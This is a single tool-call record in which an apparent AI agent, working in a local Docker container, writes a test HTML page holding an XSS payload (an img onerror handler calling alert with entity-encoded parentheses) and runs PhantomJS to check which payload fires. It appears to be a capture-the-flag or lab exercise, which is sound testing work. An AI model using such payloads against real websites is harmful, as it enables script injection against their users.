# Action Call Record

## Action

- Name: directly_call_tool
- Human Readable Thought: 

## Params

```json
{"@action":"directly_call_tool","directly_call_expectations":"~10s, 在容器内手动创建测试HTML并运行PhantomJS验证哪种payload能触发alert","directly_call_identifier":"test_phantomjs_alert","directly_call_tool_name":"bash","directly_call_tool_params":{"command":"docker exec a334d8eb8a78 bash -c 'cd /python-docker \u0026\u0026 cat \u003e /tmp/test1.html \u003c\u003c '\\''EOF'\\''\\n\u003chtml\u003e\u003cbody\u003e\u003cimg src=\\\"nonexist\\\" onerror=alert\u0026#40;\\\"XSS\\\"\u0026#41;\u003e\u003c/body\u003e\u003c/html\u003e\\nEOF\\npython-docker/phantomjs check.js \u003c /dev/null \u003c\u003c\u003c \\\"http://localhost:5000/../tmp/test1.html\\\" 2\u003e/dev/null; echo \\\"---\\\"; echo \\\"http://localhost:5000/static/$(ls static/ 2\u003e/dev/null | head -1)\\\" | timeout 5 phantomjs check.js 2\u003e\u00261 | head -5'","timeout":20}}
```

